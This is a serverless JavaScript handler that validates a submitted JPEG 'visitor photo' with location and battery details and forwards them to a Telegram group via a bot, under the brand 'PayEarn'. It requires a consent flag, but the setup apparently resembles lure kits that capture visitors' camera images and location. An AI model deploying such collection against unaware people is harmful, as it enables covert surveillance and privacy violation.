
function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json",
      "Cache-Control": "no-store"
    }
  });
}

export async function onRequestPost({ request, env }) {
  try {
    // Only POST requests
    if (request.method !== "POST") {
      return json({ error: "Method not allowed" }, 405);
    }

    // Verify request origin
    const origin = request.headers.get("Origin");

    if (
      origin &&
      new URL(origin).host !== new URL(request.url).host
    ) {
      return json({ error: "Invalid request origin" }, 403);
    }

    // Environment variables
    const BOT_TOKEN = env.BOT_TOKEN;
    const GROUP_CHAT_ID = env.GROUP_CHAT_ID;

    if (!BOT_TOKEN || !GROUP_CHAT_ID) {
      return json({
        error: "Bot configuration missing"
      }, 500);
    }

    // Read request body
    let body;

    try {
      body = await request.json();
    } catch {
      return json({ error: "Invalid JSON body" }, 400);
    }

    // Require explicit user consent
    if (
      body.consent !== true ||
      typeof body.photo !== "string"
    ) {
      return json({
        error: "Send confirmation required"
      }, 400);
    }

    // Validate JPEG data URL
    const match = body.photo.match(
      /^data:image\/jpeg;base64,([A-Za-z0-9+/]+={0,2})$/
    );

    if (!match) {
      return json({
        error: "Invalid JPEG photo data"
      }, 400);
    }

    const base64 = match[1];

    if (base64.length > 2200000) {
      return json({ error: "Photo too large" }, 413);
    }

    // Decode image
    const binary = atob(base64);
    const bytes = new Uint8Array(binary.length);

    for (let i = 0; i < binary.length; i++) {
      bytes[i] = binary.charCodeAt(i);
    }

    // Verify JPEG signature
    if (
      bytes.length < 3 ||
      bytes[0] !== 0xFF ||
      bytes[1] !== 0xD8 ||
      bytes[2] !== 0xFF
    ) {
      return json({
        error: "Invalid JPEG image bytes"
      }, 400);
    }

    // Prepare caption
    const location = String(
      body.location || "Not shared"
    ).slice(0, 120);

    const battery = String(
      body.battery || "Unavailable"
    ).slice(0, 60);

    const caption =
      "PayEarn visitor submission\n" +
      "Location: " + location + "\n" +
      "Battery: " + battery;

    // Build multipart body manually
    const boundary =
      "----PayEarnBoundary" + crypto.randomUUID();

    const encoder = new TextEncoder();

    const header =
      "--" + boundary + "\r\n" +
      'Content-Disposition: form-data; name="chat_id"\r\n\r\n' +
      String(GROUP_CHAT_ID) + "\r\n" +

      "--" + boundary + "\r\n" +
      'Content-Disposition: form-data; name="caption"\r\n\r\n' +
      caption + "\r\n" +

      "--" + boundary + "\r\n" +
      'Content-Disposition: form-data; name="photo"; filename="visitor-photo.jpg"\r\n' +
      "Content-Type: image/jpeg\r\n\r\n";

    const footer =
      "\r\n--" + boundary + "--\r\n";

    const headerBytes = encoder.encode(header);
    const footerBytes = encoder.encode(footer);

    const requestBody = new Uint8Array(
      headerBytes.length +
      bytes.length +
      footerBytes.length
    );

    requestBody.set(headerBytes, 0);
    requestBody.set(bytes, headerBytes.length);
    requestBody.set(
      footerBytes,
      headerBytes.length + bytes.length
    );

    // Send to Telegram
    const telegramResponse = await fetch(
      "https://api.telegram.org/bot" +
      BOT_TOKEN +
      "/sendPhoto",
      {
        method: "POST",
        headers: {
          "Content-Type":
            "multipart/form-data; boundary=" + boundary
        },
        body: requestBody
      }
    );

    const telegramResult =
      await telegramResponse.json();

    if (
      !telegramResponse.ok ||
      telegramResult.ok !== true
    ) {
      return json({
        error: "Telegram upload failed",
        telegram_description:
          telegramResult.description || "Unknown error",
        telegram_error_code:
          telegramResult.error_code || telegramResponse.status
      }, 502);
    }

    return json({
      ok: true,
      message: "Photo sent successfully"
    });

  } catch (error) {
    return json({
      error: "Server error",
      details: String(error.message || error)
    }, 500);
  }
}
